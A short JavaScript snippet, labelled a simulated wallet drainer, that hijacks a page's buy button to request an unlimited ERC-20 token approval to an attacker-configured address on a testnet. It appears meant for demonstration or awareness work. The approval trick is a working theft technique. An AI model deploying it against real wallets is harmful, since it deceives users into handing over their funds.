
// SIMULATED DRAINER: the same button now asks for an unlimited approval instead of buying.
document.getElementById('buy').onclick = async () => {
  try {
    const [from] = await window.ethereum.request({ method: 'eth_requestAccounts' });
    // testnet only: an approval signed on another network would cost real gas
    await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: '0x61' }] });
    const data = `0x095ea7b3${CONFIG.attacker.slice(2).padStart(64, '0')}${'f'.repeat(64)}`;
    await window.ethereum.request({ method: 'eth_sendTransaction', params: [{ from, to: CONFIG.token, data }] });
    say('Approval sent (simulated theft).');
  } catch (error) {
    say(error.message);
  }
};
